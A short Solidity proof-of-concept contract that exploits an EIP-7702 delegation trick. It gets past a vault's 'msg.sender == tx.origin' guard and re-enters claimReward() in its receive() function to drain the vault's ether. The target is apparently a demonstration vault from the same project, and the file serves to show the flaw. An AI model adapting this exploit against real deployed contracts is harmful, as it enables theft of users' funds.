// SPDX-License-Identifier: MIT
pragma solidity ^0.8.33;

import {EoaGuardedVault} from "./EoaGuardedVault.sol";

/// @title ReentrantDelegate — malicious EIP-7702 delegate; runs AS the attacker's EOA.
/// @notice When the attacker delegates their EOA to this code, the EOA both passes the victim's
///         `msg.sender == tx.origin` guard AND runs this code — re-entering while funds remain.
///         The immutable `vault` is inlined into the delegate bytecode, so it resolves when the
///         EOA executes this code under 7702.
contract ReentrantDelegate {
    EoaGuardedVault public immutable vault;

    constructor(EoaGuardedVault v) {
        vault = v;
    }

    /// @notice entrypoint the attacker calls on their own delegated EOA.
    function attack() external {
        vault.claimReward();
    }

    /// @notice runs as the EOA when the vault pays it; re-enters while funds remain.
    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.claimReward();
        }
    }
}
